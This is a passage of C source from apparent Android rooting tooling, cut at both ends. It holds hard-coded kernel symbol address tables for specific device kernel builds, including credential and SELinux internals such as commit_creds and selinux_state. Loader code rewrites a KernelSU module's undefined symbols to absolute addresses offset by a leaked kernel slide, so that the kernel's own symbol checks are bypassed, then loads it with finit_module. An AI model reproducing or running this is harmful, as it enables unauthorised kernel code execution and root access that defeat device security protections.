    {"ns_get_path", UINT64_C(0xffffffc0807bcb88)},
    {"param_ops_bool", UINT64_C(0xffffffc081385f28)},
    {"path_get", UINT64_C(0xffffffc0801b6348)},
    {"path_mount", UINT64_C(0xffffffc080387d20)},
    {"path_put", UINT64_C(0xffffffc0801bd014)},
    {"path_umount", UINT64_C(0xffffffc0807a6344)},
    {"policydb_context_isvalid", UINT64_C(0xffffffc08025677c)},
    {"policydb_destroy", UINT64_C(0xffffffc08093a9ac)},
    {"policydb_filenametr_search", UINT64_C(0xffffffc080441460)},
    {"policydb_load_isids", UINT64_C(0xffffffc08093ae80)},
    {"policydb_read", UINT64_C(0xffffffc08093b1dc)},
    {"policydb_write", UINT64_C(0xffffffc08093cf90)},
    {"prepare_creds", UINT64_C(0xffffffc08026c000)},
    {"prepare_to_wait_event", UINT64_C(0xffffffc080133bfc)},
    {"put_unused_fd", UINT64_C(0xffffffc0802476ac)},
    {"queue_work_on", UINT64_C(0xffffffc08019ab04)},
    {"refcount_warn_saturate", UINT64_C(0xffffffc08011a560)},
    {"register_kprobe", UINT64_C(0xffffffc080616c98)},
    {"register_kretprobe", UINT64_C(0xffffffc080617d40)},
    {"schedule", UINT64_C(0xffffffc0813175ec)},
    {"scnprintf", UINT64_C(0xffffffc080410f6c)},
    {"seccomp_filter_release", UINT64_C(0xffffffc0802a5298)},
    {"security_bounded_transition", UINT64_C(0xffffffc08094064c)},
    {"security_release_secctx", UINT64_C(0xffffffc0800559a4)},
    {"security_secctx_to_secid", UINT64_C(0xffffffc08092a914)},
    {"security_secid_to_secctx", UINT64_C(0xffffffc08027caf0)},
    {"selinux_blob_sizes", UINT64_C(0xffffffc081a2eaf8)},
    {"selinux_setprocattr", UINT64_C(0xffffffc0802db638)},
    {"selinux_state", UINT64_C(0xffffffc082959630)},
    {"selinux_status_update_policyload", UINT64_C(0xffffffc08093841c)},
    {"selnl_notify_policyload", UINT64_C(0xffffffc080937c14)},
    {"set_cred_ucounts", UINT64_C(0xffffffc0802d7b50)},
    {"set_fs_pwd", UINT64_C(0xffffffc08041d254)},
    {"set_groups", UINT64_C(0xffffffc0800982f0)},
    {"sidtab_context_to_sid", UINT64_C(0xffffffc080257ddc)},
    {"sidtab_destroy", UINT64_C(0xffffffc0809398d0)},
    {"sidtab_search_entry", UINT64_C(0xffffffc080198640)},
    {"sidtab_sid2str_get", UINT64_C(0xffffffc0803b254c)},
    {"sidtab_sid2str_put", UINT64_C(0xffffffc0803b2724)},
    {"sized_strscpy", UINT64_C(0xffffffc080143a80)},
    {"snprintf", UINT64_C(0xffffffc080110fbc)},
    {"sprintf", UINT64_C(0xffffffc080110004)},
    {"sscanf", UINT64_C(0xffffffc080379b74)},
    {"static_key_count", UINT64_C(0xffffffc0801cf318)},
    {"static_key_disable", UINT64_C(0xffffffc0807161e4)},
    {"static_key_enable", UINT64_C(0xffffffc080065790)},
    {"stop_machine", UINT64_C(0xffffffc080608264)},
    {"strchr", UINT64_C(0xffffffc080221dfc)},
    {"strchrnul", UINT64_C(0xffffffc08045f294)},
    {"strcmp", UINT64_C(0xffffffc08022de80)},
    {"strlen", UINT64_C(0xffffffc080221f50)},
    {"strncmp", UINT64_C(0xffffffc080296390)},
    {"strncpy_from_user", UINT64_C(0xffffffc0801b5738)},
    {"strncpy_from_user_nofault", UINT64_C(0xffffffc08071f298)},
    {"strnlen", UINT64_C(0xffffffc080228ba8)},
    {"strrchr", UINT64_C(0xffffffc0803d7100)},
    {"strsep", UINT64_C(0xffffffc08037c614)},
    {"strstr", UINT64_C(0xffffffc080121020)},
    {"symtab_insert", UINT64_C(0xffffffc0809390c4)},
    {"symtab_search", UINT64_C(0xffffffc08014ec70)},
    {"synchronize_rcu", UINT64_C(0xffffffc0802e1e8c)},
    {"synchronize_rcu_tasks_trace", UINT64_C(0xffffffc0805becf0)},
    {"system_percpu_wq", UINT64_C(0xffffffc081a24150)},
    {"task_work_add", UINT64_C(0xffffffc0802a482c)},
    {"tasklist_lock", UINT64_C(0xffffffc0826a7040)},
    {"tracepoint_probe_register_prio", UINT64_C(0xffffffc08061d838)},
    {"tracepoint_probe_unregister", UINT64_C(0xffffffc08061d98c)},
    {"try_module_get", UINT64_C(0xffffffc08017a388)},
    {"unregister_kprobe", UINT64_C(0xffffffc0806175c8)},
    {"unregister_kretprobe", UINT64_C(0xffffffc080618234)},
    {"up_read", UINT64_C(0xffffffc080115630)},
    {"up_write", UINT64_C(0xffffffc080122cec)},
    {"validate_usercopy_range", UINT64_C(0xffffffc081a245c8)},
    {"vmalloc_noprof", UINT64_C(0xffffffc0803ba244)},
    {"param_ops_charp", UINT64_C(0xffffffc081385f08)},
    {"down_read_trylock", UINT64_C(0xffffffc080133914)},
    {"get_free_pages_noprof", UINT64_C(0xffffffc080260614)},
    {"dentry_path_raw", UINT64_C(0xffffffc080297ce8)},
    {"free_pages", UINT64_C(0xffffffc0802839f0)},
    {"__arm64_sys_unshare", UINT64_C(0xffffffc08054270c)},
    {"sort", UINT64_C(0xffffffc0803261d4)},
    {"bsearch", UINT64_C(0xffffffc0801dd7e8)},
    {"_raw_write_lock", UINT64_C(0xffffffc081321900)},
    {"_raw_write_unlock", UINT64_C(0xffffffc081321b24)},
    {"_ctype", UINT64_C(0xffffffc0815ae9ec)},
    {"strncasecmp", UINT64_C(0xffffffc0802222cc)},
    {"__cpu_possible_mask", UINT64_C(0xffffffc081a24130)},
    {"__sw_hweight64", UINT64_C(0xffffffc08014c9bc)},
    {"__per_cpu_offset", UINT64_C(0xffffffc0826ac360)},
    {"vzalloc_noprof", UINT64_C(0xffffffc0803ba37c)},
    {"vfree", UINT64_C(0xffffffc080282f94)},
    {"strndup_user", UINT64_C(0xffffffc08019e0cc)},
    {"uts_sem", UINT64_C(0xffffffc0826d18b8)},
    {"init_uts_ns", UINT64_C(0xffffffc082856610)},
    {"shmem_file_setup", UINT64_C(0xffffffc0803c875c)},
    {"ktime_get_with_offset", UINT64_C(0xffffffc0801d43ac)},
    {"ns_to_timespec64", UINT64_C(0xffffffc0801e0c24)},
    {"audit_log_end", UINT64_C(0xffffffc0802dcca4)},
    {"audit_log_format", UINT64_C(0xffffffc0802dd848)},
    {"audit_log_n_untrustedstring", UINT64_C(0xffffffc080608a04)},
    {"audit_log_start", UINT64_C(0xffffffc0802dc1f8)},
    {"bpf_get_btf_vmlinux", UINT64_C(0xffffffc0806843a8)},
    {"btf_find_by_name_kind", UINT64_C(0xffffffc0806cfecc)},
    {"btf_name_by_offset", UINT64_C(0xffffffc0806cfff8)},
    {"btf_type_by_id", UINT64_C(0xffffffc08040a1b4)},
    {"btf_type_skip_modifiers", UINT64_C(0xffffffc0806d04b8)},
    {"cap_capable", UINT64_C(0xffffffc0801f0bb8)},
    {"copy_from_kernel_nofault", UINT64_C(0xffffffc08011f40c)},
    {"init_user_ns", UINT64_C(0xffffffc0826d10d8)},
    {"inode_owner_or_capable", UINT64_C(0xffffffc08026d204)},
    {"security_validate_transition", UINT64_C(0xffffffc080437438)},
    {"anon_inode_getfd", UINT64_C(0xffffffc0802da3b8)},
    {"fsnotify_destroy_group", UINT64_C(0xffffffc0803809b4)},
    {"mutex_trylock", UINT64_C(0xffffffc081319b88)},
};

/*
 * lhasa 6.18.21-abogki587179908 的 UND 符号链接地址（由 98260 ksu_symbols.inc
 * v3 段抽取）。运行时统一加 kernel_slide。
 */
static const struct ksu_symbol ksu_symbols_v3[] = {
    {"___ratelimit", UINT64_C(0xffffffc0801cc97c)},
    {"__alloc_pages_noprof", UINT64_C(0xffffffc0801ad460)},
    {"__arch_copy_from_user", UINT64_C(0xffffffc080221e40)},
    {"__arch_copy_to_user", UINT64_C(0xffffffc08022f4c0)},
    {"__arm64_sys_close", UINT64_C(0xffffffc080791578)},
    {"__arm64_sys_setns", UINT64_C(0xffffffc08055e41c)},
    {"__check_object_size", UINT64_C(0xffffffc0801150a4)},
    {"__copy_overflow", UINT64_C(0xffffffc080271ed8)},
    {"__cpu_online_mask", UINT64_C(0xffffffc0826bbf28)},
    {"__fortify_panic", UINT64_C(0xffffffc08004c348)},
    {"__free_pages", UINT64_C(0xffffffc0801c6320)},
    {"__hashtab_insert", UINT64_C(0xffffffc080936f80)},
    {"__init_waitqueue_head", UINT64_C(0xffffffc0801ab1ec)},
    {"__kmalloc_cache_noprof", UINT64_C(0xffffffc0801a8980)},
    {"__kmalloc_noprof", UINT64_C(0xffffffc0801a91f0)},
    {"__kvmalloc_node_noprof", UINT64_C(0xffffffc0801a96b8)},
    {"__list_add_valid_or_report", UINT64_C(0xffffffc08004f7e8)},
    {"__list_del_entry_valid_or_report", UINT64_C(0xffffffc080113718)},
    {"__mutex_init", UINT64_C(0xffffffc0801ab860)},
    {"__num_online_cpus", UINT64_C(0xffffffc0826bbf50)},
    {"__put_cred", UINT64_C(0xffffffc08026f7fc)},
    {"__put_task_struct_rcu_cb", UINT64_C(0xffffffc08029c524)},
    {"__rcu_read_lock", UINT64_C(0xffffffc080111aec)},
    {"__rcu_read_unlock", UINT64_C(0xffffffc080111b08)},
    {"__set_fixmap", UINT64_C(0xffffffc08037e738)},
    {"__stack_chk_fail", UINT64_C(0xffffffc08130fecc)},
    {"__task_pid_nr_ns", UINT64_C(0xffffffc08015fd9c)},
    {"__tracepoint_sys_enter", UINT64_C(0xffffffc082876838)},
    {"__wake_up", UINT64_C(0xffffffc0801687fc)},
    {"__warn_printk", UINT64_C(0xffffffc08004e93c)},
    {"_copy_to_iter", UINT64_C(0xffffffc080144de4)},
    {"_find_first_bit", UINT64_C(0xffffffc08011ae58)},
    {"_find_next_bit", UINT64_C(0xffffffc08011b518)},
    {"_printk", UINT64_C(0xffffffc080177324)},
    {"_raw_read_lock", UINT64_C(0xffffffc0813204b4)},
    {"_raw_read_unlock", UINT64_C(0xffffffc081320658)},
    {"_raw_spin_lock", UINT64_C(0xffffffc0813200c8)},
    {"_raw_spin_lock_irq", UINT64_C(0xffffffc0813201d0)},
    {"_raw_spin_lock_irqsave", UINT64_C(0xffffffc081320134)},
    {"_raw_spin_unlock", UINT64_C(0xffffffc0813202bc)},
    {"_raw_spin_unlock_irq", UINT64_C(0xffffffc081320364)},
    {"_raw_spin_unlock_irqrestore", UINT64_C(0xffffffc081320308)},
    {"_raw_write_lock_irq", UINT64_C(0xffffffc081320968)},
    {"_raw_write_unlock_irq", UINT64_C(0xffffffc081320ac0)},
    {"abort_creds", UINT64_C(0xffffffc0800aec54)},
    {"alloc_uid", UINT64_C(0xffffffc08047811c)},
    {"alt_cb_patch_nops", UINT64_C(0xffffffc08131349c)},
    {"anon_inode_create_getfile", UINT64_C(0xffffffc0800a5908)},
    {"anon_inode_getfile", UINT64_C(0xffffffc0801ab374)},
    {"arm64_use_ng_mappings", UINT64_C(0xffffffc0826bbe0c)},
    {"avc_has_perm", UINT64_C(0xffffffc080199ed8)},
    {"avc_ss_reset", UINT64_C(0xffffffc08092d6dc)},
    {"avtab_alloc", UINT64_C(0xffffffc080938110)},
    {"avtab_destroy", UINT64_C(0xffffffc080938040)},
    {"avtab_insert_nonunique", UINT64_C(0xffffffc080937d60)},
    {"avtab_search_node", UINT64_C(0xffffffc08011b2e4)},
    {"avtab_search_node_next", UINT64_C(0xffffffc08011ad30)},
    {"bcmp", UINT64_C(0xffffffc08019cc04)},
    {"bin2hex", UINT64_C(0xffffffc080a1bf5c)},
    {"caches_clean_inval_pou", UINT64_C(0xffffffc0802aba20)},
    {"call_rcu", UINT64_C(0xffffffc0801136f0)},
    {"change_pid", UINT64_C(0xffffffc0800c5490)},
    {"commit_creds", UINT64_C(0xffffffc0802beed8)},
    {"cond_compute_av", UINT64_C(0xffffffc08011b27c)},
    {"copy_from_user_nofault", UINT64_C(0xffffffc080451500)},
    {"copy_to_kernel_nofault", UINT64_C(0xffffffc080470bd8)},
    {"copy_to_user_nofault", UINT64_C(0xffffffc08071ecdc)},
    {"crypto_alloc_shash", UINT64_C(0xffffffc08007deb4)},
    {"crypto_destroy_tfm", UINT64_C(0xffffffc0800ea410)},
    {"crypto_shash_digest", UINT64_C(0xffffffc0800ea618)},
    {"current_is_single_threaded", UINT64_C(0xffffffc08005f790)},
    {"d_path", UINT64_C(0xffffffc080132c20)},
    {"dcache_clean_inval_poc", UINT64_C(0xffffffc0802abbd4)},
    {"dentry_open", UINT64_C(0xffffffc08043134c)},
    {"dentry_open_nonotify", UINT64_C(0xffffffc080790af4)},
    {"down_read", UINT64_C(0xffffffc081317748)},
    {"down_write", UINT64_C(0xffffffc081317da0)},
    {"ebitmap_contains", UINT64_C(0xffffffc08019bccc)},
    {"ebitmap_destroy", UINT64_C(0xffffffc0801a3888)},
    {"ebitmap_equal", UINT64_C(0xffffffc08019ceec)},
    {"ebitmap_get_bit", UINT64_C(0xffffffc08019bc64)},
    {"ebitmap_set_bit", UINT64_C(0xffffffc080225120)},
    {"ext4_unregister_sysfs", UINT64_C(0xffffffc08084f1f0)},
    {"fd_install", UINT64_C(0xffffffc080126638)},
    {"fget", UINT64_C(0xffffffc080169a08)},
    {"filp_close", UINT64_C(0xffffffc0802a020c)},
    {"filp_open", UINT64_C(0xffffffc080790d68)},
    {"find_pid_ns", UINT64_C(0xffffffc0800cfc58)},
    {"find_task_by_vpid", UINT64_C(0xffffffc08013d7cc)},
    {"find_vpid", UINT64_C(0xffffffc08023fffc)},
    {"finish_wait", UINT64_C(0xffffffc080131244)},
    {"fput", UINT64_C(0xffffffc0801693ac)},
    {"free_pids", UINT64_C(0xffffffc0802d6f34)},
    {"free_uid", UINT64_C(0xffffffc080286b2c)},
    {"fsnotify_add_mark", UINT64_C(0xffffffc0807c78bc)},
    {"fsnotify_alloc_group", UINT64_C(0xffffffc0802d5300)},
    {"fsnotify_destroy_mark", UINT64_C(0xffffffc08045d150)},
    {"fsnotify_init_mark", UINT64_C(0xffffffc0803c0fb0)},
    {"fsnotify_put_group", UINT64_C(0xffffffc08042a118)},
    {"fsnotify_put_mark", UINT64_C(0xffffffc08028505c)},
    {"generic_file_llseek", UINT64_C(0xffffffc0802deac8)},
    {"get_pid_task", UINT64_C(0xffffffc0801b0578)},
    {"get_task_cred", UINT64_C(0xffffffc08004b388)},
    {"get_unused_fd_flags", UINT64_C(0xffffffc08011ba74)},
    {"groups_alloc", UINT64_C(0xffffffc080562310)},
    {"groups_free", UINT64_C(0xffffffc080286454)},
    {"groups_sort", UINT64_C(0xffffffc0805623e0)},
    {"ihold", UINT64_C(0xffffffc0801ab414)},
    {"init_mm", UINT64_C(0xffffffc082795c40)},
    {"init_pid_ns", UINT64_C(0xffffffc0826e2270)},
    {"init_task", UINT64_C(0xffffffc0826cf240)},
    {"init_wait_entry", UINT64_C(0xffffffc08028ed00)},
    {"iput", UINT64_C(0xffffffc0801fe46c)},
    {"iterate_dir", UINT64_C(0xffffffc080365ca0)},
    {"kallsyms_lookup", UINT64_C(0xffffffc0805f4884)},
    {"kallsyms_lookup_name", UINT64_C(0xffffffc0805f4260)},
    {"kallsyms_lookup_size_offset", UINT64_C(0xffffffc0805f4778)},
    {"kallsyms_on_each_symbol", UINT64_C(0xffffffc0805f4554)},
    {"kasan_flag_enabled", UINT64_C(0xffffffc082956438)},
    {"kasprintf", UINT64_C(0xffffffc08008caf4)},
    {"kern_path", UINT64_C(0xffffffc080376a24)},
    {"kernel_read", UINT64_C(0xffffffc08037bfd4)},
    {"kernel_write", UINT64_C(0xffffffc080791e84)},
    {"kfree", UINT64_C(0xffffffc080119a4c)},
    {"kick_all_cpus_sync", UINT64_C(0xffffffc08037e704)},
    {"kmalloc_caches", UINT64_C(0xffffffc081a27418)},
    {"kmemdup_noprof", UINT64_C(0xffffffc0802d96e4)},
    {"kmemdup_nul", UINT64_C(0xffffffc0802d1d2c)},
    {"kobject_del", UINT64_C(0xffffffc0813030bc)},
    {"krealloc_node_align_noprof", UINT64_C(0xffffffc08040d8e0)},
    {"kstrdup", UINT64_C(0xffffffc0802d15c8)},
    {"kstrtouint", UINT64_C(0xffffffc080273788)},
    {"kstrtoull", UINT64_C(0xffffffc080273808)},
    {"ksys_unshare", UINT64_C(0xffffffc0804400a8)},
    {"ktime_get", UINT64_C(0xffffffc08014f090)},
    {"kvfree", UINT64_C(0xffffffc08015b688)},
    {"kvfree_call_rcu", UINT64_C(0xffffffc08015b258)},
    {"kvrealloc_node_align_noprof", UINT64_C(0xffffffc0807563e4)},
    {"mem_alloc_profiling_key", UINT64_C(0xffffffc082970d00)},
    {"memchr", UINT64_C(0xffffffc0802204a4)},
    {"memcpy", UINT64_C(0xffffffc0812fa4ec)},
    {"memset", UINT64_C(0xffffffc080483808)},
    {"memstart_addr", UINT64_C(0xffffffc081a1fcf0)},
    {"mls_compute_context_len", UINT64_C(0xffffffc08047d054)},
    {"mls_context_to_sid", UINT64_C(0xffffffc080224f08)},
    {"mls_sid_to_context", UINT64_C(0xffffffc08047cd98)},
    {"mntns_operations", UINT64_C(0xffffffc0813b65f0)},
    {"module_put", UINT64_C(0xffffffc0801667e8)},
    {"mutex_lock", UINT64_C(0xffffffc08131a98c)},
    {"mutex_lock_interruptible", UINT64_C(0xffffffc08131afe4)},
    {"mutex_unlock", UINT64_C(0xffffffc08131aa70)},
    {"noop_llseek", UINT64_C(0xffffffc080791954)},
    {"ns_get_path", UINT64_C(0xffffffc0807bbfcc)},
    {"param_ops_bool", UINT64_C(0xffffffc081385f28)},
    {"path_get", UINT64_C(0xffffffc0801ab29c)},
    {"path_mount", UINT64_C(0xffffffc080373af0)},
    {"path_put", UINT64_C(0xffffffc0801b5270)},
    {"path_umount", UINT64_C(0xffffffc0807a5788)},
    {"policydb_context_isvalid", UINT64_C(0xffffffc08025805c)},
    {"policydb_destroy", UINT64_C(0xffffffc080938cac)},
    {"policydb_filenametr_search", UINT64_C(0xffffffc08044c780)},
    {"policydb_load_isids", UINT64_C(0xffffffc080939180)},
    {"policydb_read", UINT64_C(0xffffffc0809394dc)},
    {"policydb_write", UINT64_C(0xffffffc08093b290)},
    {"prepare_creds", UINT64_C(0xffffffc08026daa0)},
    {"prepare_to_wait_event", UINT64_C(0xffffffc08013aab4)},
    {"put_unused_fd", UINT64_C(0xffffffc08029adf8)},
    {"queue_work_on", UINT64_C(0xffffffc08019db48)},
    {"refcount_warn_saturate", UINT64_C(0xffffffc08011a470)},
    {"register_kprobe", UINT64_C(0xffffffc0806166b4)},
    {"register_kretprobe", UINT64_C(0xffffffc08061775c)},
    {"schedule", UINT64_C(0xffffffc08131651c)},
    {"scnprintf", UINT64_C(0xffffffc0802d0640)},
    {"seccomp_filter_release", UINT64_C(0xffffffc0802a0f40)},
    {"security_bounded_transition", UINT64_C(0xffffffc08093e94c)},
    {"security_release_secctx", UINT64_C(0xffffffc08005805c)},
    {"security_secctx_to_secid", UINT64_C(0xffffffc080928c14)},
    {"security_secid_to_secctx", UINT64_C(0xffffffc080290590)},
    {"selinux_blob_sizes", UINT64_C(0xffffffc081a31af8)},
    {"selinux_setprocattr", UINT64_C(0xffffffc0802e9db4)},
    {"selinux_state", UINT64_C(0xffffffc082969630)},
    {"selinux_status_update_policyload", UINT64_C(0xffffffc08093671c)},
    {"selnl_notify_policyload", UINT64_C(0xffffffc080935f14)},
    {"set_cred_ucounts", UINT64_C(0xffffffc0802d3d4c)},
    {"set_fs_pwd", UINT64_C(0xffffffc08041a36c)},
    {"set_groups", UINT64_C(0xffffffc0800a5038)},
    {"sidtab_context_to_sid", UINT64_C(0xffffffc0802596bc)},
    {"sidtab_destroy", UINT64_C(0xffffffc080937bd0)},
    {"sidtab_search_entry", UINT64_C(0xffffffc08019b684)},
    {"sidtab_sid2str_get", UINT64_C(0xffffffc0802d9570)},
    {"sidtab_sid2str_put", UINT64_C(0xffffffc0802d9748)},
    {"sized_strscpy", UINT64_C(0xffffffc080148124)},
    {"snprintf", UINT64_C(0xffffffc080110fbc)},
    {"sprintf", UINT64_C(0xffffffc080110004)},
    {"sscanf", UINT64_C(0xffffffc080272d74)},
    {"static_key_count", UINT64_C(0xffffffc0801c6308)},
    {"static_key_disable", UINT64_C(0xffffffc080715d58)},
    {"static_key_enable", UINT64_C(0xffffffc08005e46c)},
    {"stop_machine", UINT64_C(0xffffffc080607ca4)},
    {"strchr", UINT64_C(0xffffffc080225938)},
    {"strchrnul", UINT64_C(0xffffffc080460eac)},
    {"strcmp", UINT64_C(0xffffffc080221a10)},
    {"strlen", UINT64_C(0xffffffc080225a90)},
    {"strncmp", UINT64_C(0xffffffc080226980)},
    {"strncpy_from_user", UINT64_C(0xffffffc0801aa68c)},
    {"strncpy_from_user_nofault", UINT64_C(0xffffffc08071ee0c)},
    {"strnlen", UINT64_C(0xffffffc08022f928)},
    {"strrchr", UINT64_C(0xffffffc0803d3e80)},
    {"strsep", UINT64_C(0xffffffc080303650)},
    {"strstr", UINT64_C(0xffffffc080134b18)},
    {"symtab_insert", UINT64_C(0xffffffc0809373c4)},
    {"symtab_search", UINT64_C(0xffffffc0801280c0)},
    {"synchronize_rcu", UINT64_C(0xffffffc0802c5a00)},
    {"synchronize_rcu_tasks_trace", UINT64_C(0xffffffc0805be558)},
    {"system_percpu_wq", UINT64_C(0xffffffc081a27150)},
    {"task_work_add", UINT64_C(0xffffffc0802a04d4)},
    {"tasklist_lock", UINT64_C(0xffffffc0826b7040)},
    {"tracepoint_probe_register_prio", UINT64_C(0xffffffc08061d254)},
    {"tracepoint_probe_unregister", UINT64_C(0xffffffc08061d3a8)},
    {"try_module_get", UINT64_C(0xffffffc080166588)},
    {"unregister_kprobe", UINT64_C(0xffffffc080616fe4)},
    {"unregister_kretprobe", UINT64_C(0xffffffc080617c50)},
    {"up_read", UINT64_C(0xffffffc080115540)},
    {"up_write", UINT64_C(0xffffffc080120268)},
    {"validate_usercopy_range", UINT64_C(0xffffffc081a275c8)},
    {"vmalloc_noprof", UINT64_C(0xffffffc0803c4860)},
    {"param_ops_charp", UINT64_C(0xffffffc081385f08)},
    {"down_read_trylock", UINT64_C(0xffffffc08013a7cc)},
    {"get_free_pages_noprof", UINT64_C(0xffffffc0802685f0)},
    {"dentry_path_raw", UINT64_C(0xffffffc080225420)},
    {"free_pages", UINT64_C(0xffffffc080289020)},
    {"__arm64_sys_unshare", UINT64_C(0xffffffc080541f0c)},
    {"sort", UINT64_C(0xffffffc080320278)},
    {"bsearch", UINT64_C(0xffffffc0801e6388)},
    {"_raw_write_lock", UINT64_C(0xffffffc081320830)},
    {"_raw_write_unlock", UINT64_C(0xffffffc081320a54)},
    {"_ctype", UINT64_C(0xffffffc0815aea2c)},
    {"strncasecmp", UINT64_C(0xffffffc080225f5c)},
    {"__cpu_possible_mask", UINT64_C(0xffffffc081a27130)},
    {"__sw_hweight64", UINT64_C(0xffffffc080153dc8)},
    {"__per_cpu_offset", UINT64_C(0xffffffc0826bc360)},
    {"vzalloc_noprof", UINT64_C(0xffffffc0803c4998)},
    {"vfree", UINT64_C(0xffffffc0802885c4)},
    {"strndup_user", UINT64_C(0xffffffc08011ddc0)},
    {"uts_sem", UINT64_C(0xffffffc0826e18b8)},
    {"init_uts_ns", UINT64_C(0xffffffc082866290)},
    {"shmem_file_setup", UINT64_C(0xffffffc0803add10)},
    {"ktime_get_with_offset", UINT64_C(0xffffffc0801d30d8)},
    {"ns_to_timespec64", UINT64_C(0xffffffc0801e9d68)},
    {"audit_log_end", UINT64_C(0xffffffc0802e8078)},
    {"audit_log_format", UINT64_C(0xffffffc0802e8c1c)},
    {"audit_log_n_untrustedstring", UINT64_C(0xffffffc080608444)},
    {"audit_log_start", UINT64_C(0xffffffc0802e75cc)},
    {"bpf_get_btf_vmlinux", UINT64_C(0xffffffc080683f1c)},
    {"btf_find_by_name_kind", UINT64_C(0xffffffc0806cfa40)},
    {"btf_name_by_offset", UINT64_C(0xffffffc0806cfb6c)},
    {"btf_type_by_id", UINT64_C(0xffffffc08040a898)},
    {"btf_type_skip_modifiers", UINT64_C(0xffffffc0806d002c)},
    {"cap_capable", UINT64_C(0xffffffc0801ef0b8)},
    {"copy_from_kernel_nofault", UINT64_C(0xffffffc080132fdc)},
    {"init_user_ns", UINT64_C(0xffffffc0826e10d8)},
    {"inode_owner_or_capable", UINT64_C(0xffffffc08026e674)},
    {"security_validate_transition", UINT64_C(0xffffffc0802cfad0)},
    {"anon_inode_getfd", UINT64_C(0xffffffc08023b6c0)},
    {"fsnotify_destroy_group", UINT64_C(0xffffffc080429f7c)},
    {"mutex_trylock", UINT64_C(0xffffffc08131af38)},
};

static const struct ksu_symbol *ksu_symbols = ksu_symbols_v2;
/* v2/v3 长度不同，按所选内核 build 动态计数（select_ksu_table 设置）。 */
static size_t ksu_sym_count = sizeof(ksu_symbols_v2) / sizeof(ksu_symbols_v2[0]);

/* 按 uname 选符号表：lhasa（abogki587179908）用 v3，其余沿用 v2。 */
static void select_ksu_table(void)
{
    struct utsname u;

    if (uname(&u) != 0)
        return;
    if (strstr(u.release, "-abogki587179908-4k")) {
        ksu_symbols = ksu_symbols_v3;
        ksu_sym_count = sizeof(ksu_symbols_v3) / sizeof(ksu_symbols_v3[0]);
    }
}


static const struct ksu_symbol *ksu_symbol_find(const char *name)
{
    size_t i;

    /*
     * 线性查找。二分要求严格字典序，跨版本换表时只要有一条排错就会静默
     * 查不到，而两百多条的 strcmp 开销可以忽略。
     */
    for (i = 0; i < ksu_sym_count; i++)
        if (!strcmp(name, ksu_symbols[i].name))
            return &ksu_symbols[i];
    return NULL;
}

static int ksu_read_file(const char *path, unsigned char **out, size_t *out_size)
{
    struct stat st;
    unsigned char *buffer;
    size_t done = 0;
    int fd;

    *out = NULL;
    *out_size = 0;
    fd = open(path, O_RDONLY | O_CLOEXEC);
    if (fd < 0)
        return -1;
    if (fstat(fd, &st) || st.st_size <= 0 || st.st_size > (off_t)(16 * 1024 * 1024)) {
        close(fd);
        return -1;
    }
    buffer = malloc((size_t)st.st_size);
    if (!buffer) {
        close(fd);
        return -1;
    }
    while (done < (size_t)st.st_size) {
        ssize_t n = read(fd, buffer + done, (size_t)st.st_size - done);

        if (n <= 0) {
            free(buffer);
            close(fd);
            return -1;
        }
        done += (size_t)n;
    }
    close(fd);
    *out = buffer;
    *out_size = done;
    return 0;
}

/*
 * 模块的 UND 符号在内核侧解析不了，simplify_symbols 会拒。
 * 这里把每个 UND 符号的 st_value 直接改成内核绝对地址、shndx 改成 SHN_ABS：
 * 简化阶段对 SHN_ABS 只采信 st_value，不再走符号解析。
 */
static int ksu_patch_module(unsigned char *image, size_t size,
                            int *patched, int *missing)
{
    Elf64_Ehdr *eh;
    Elf64_Shdr *sh;
    Elf64_Sym *symbols;
    const char *strtab;
    size_t i;

    *patched = 0;
    *missing = 0;

    if (size < sizeof(Elf64_Ehdr))
        return -1;
    eh = (Elf64_Ehdr *)image;
    if (memcmp(eh->e_ident, ELFMAG, SELFMAG) != 0 ||
        eh->e_ident[EI_CLASS] != ELFCLASS64 ||
        eh->e_type != ET_REL || eh->e_machine != EM_AARCH64)
        return -1;
    if (!eh->e_shoff || eh->e_shnum == 0 || eh->e_shentsize != sizeof(Elf64_Shdr))
        return -1;
    if ((size_t)eh->e_shoff + (size_t)eh->e_shnum * sizeof(Elf64_Shdr) > size)
        return -1;
    sh = (Elf64_Shdr *)(image + eh->e_shoff);

    for (i = 0; i < eh->e_shnum; i++) {
        size_t index, count;

        if (sh[i].sh_type != SHT_SYMTAB)
            continue;
        if (sh[i].sh_link >= eh->e_shnum)
            return -1;
        if ((size_t)sh[i].sh_offset + sh[i].sh_size > size)
            return -1;

        symbols = (Elf64_Sym *)(image + sh[i].sh_offset);
        count = sh[i].sh_size / sizeof(Elf64_Sym);
        strtab = (const char *)(image + sh[sh[i].sh_link].sh_offset);

        for (index = 1; index < count; index++) {
            const struct ksu_symbol *found;

            if (symbols[index].st_shndx != SHN_UNDEF || !symbols[index].st_name)
                continue;
            if (symbols[index].st_name >= sh[sh[i].sh_link].sh_size)
                return -1;

            found = ksu_symbol_find(strtab + symbols[index].st_name);
            if (!found) {
                printf("KSU_SYMBOL_MISS name=%s\n", strtab + symbols[index].st_name);
                (*missing)++;
                continue;
            }
            symbols[index].st_value = found->link + kernel_slide;
            symbols[index].st_shndx = SHN_ABS;
            (*patched)++;
        }
        return 0;
    }
    return -1;
}

/*
 * 打补丁后走 memfd + finit_module。返回 0 表示内核接受了模块。
 * EEXIST 单独处理：同名模块已在内核里，和"加载失败"不是一回事。
 */
static int load_kernelsu_module(void)
{
    unsigned char *image = NULL;
    size_t size = 0, done = 0;
    int patched = 0, missing = 0;
    int fd, result, saved_errno;

    /* ksufd 是 KSU 的硬前置：ksu_syscall_table 由它填，缺了会让所有 execve
     * 返回 ENOSYS，设备只能重启。先确认能读，读不到就不加载 KSU。 */
    {
        unsigned char *probe = NULL;
        size_t psize = 0;

        if (ksu_read_file(ksufd_module_path, &probe, &psize)) {
            printf("KSU_ABORT reason=ksufd_unreadable path=%s errno=%d\n",
                   ksufd_module_path, errno);
            return -1;
        }
        free(probe);
    }

    if (ksu_read_file(ksu_module_path, &image, &size)) {
        printf("KSU_LOAD_FAIL stage=read path=%s errno=%d\n", ksu_module_path, errno);
        return -1;
    }
    if (ksu_patch_module(image, size, &patched, &missing)) {
        printf("KSU_LOAD_FAIL stage=elf size=%zu\n", size);
        free(image);
        return -1;
    }
    printf("KSU_PATCH_SYMBOLS patched=%d missing=%d slide=%#llx\n",
           patched, missing, kernel_slide);
    fflush(stdout);
    {
        FILE *pf = fopen("/data/local/tmp/ksu_patched.ko", "wb");
        if (pf) {
            fwrite(image, 1, size, pf);
            fclose(pf);
            printf("KSU_PATCHED_FILE size=%zu\n", size);
        }
    }

    /* 缺一两个非关键 UND 不阻断；缺得多说明符号表根本不匹配 */
